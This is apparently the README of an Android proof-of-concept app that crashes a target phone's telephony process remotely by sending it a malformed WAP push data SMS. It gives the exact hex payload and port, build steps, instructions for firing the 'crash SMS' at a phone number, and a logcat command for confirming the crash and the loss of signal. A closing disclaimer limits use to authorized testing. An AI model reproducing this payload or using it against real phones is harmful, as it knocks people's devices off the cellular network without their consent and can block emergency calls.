## Payload

```
01 06 88 80 80 80 00 BE   → sent as a data SMS to port 2948
```

## Build

```
./gradlew assembleDebug
```

Output: `app/build/outputs/apk/debug/app-debug.apk`

Requires an Android SDK. Create `local.properties` with your SDK path (Android Studio
does this automatically):

```
sdk.dir=/path/to/Android/sdk
```

## Use

Install on a sender device, enter (or auto-fill from an active SIM) the target number,
pick the sending SIM, and tap **SEND CRASH SMS**. Observe on the target:

```
adb logcat | grep -E 'NegativeArraySize|WapPushOverSms|com.android.phone'
```

Expected: `FATAL EXCEPTION` in `com.android.phone` within ~1–2s and a PID change for
that process, with a brief loss of signal.

- `minSdk` 30, `targetSdk`/`compileSdk` 35.
- Requires `SEND_SMS`, `READ_PHONE_NUMBERS`, `READ_PHONE_STATE`.

## Disclaimer

For authorized security research and testing on devices you own or have explicit
permission to test. Do not use against systems or people without consent.
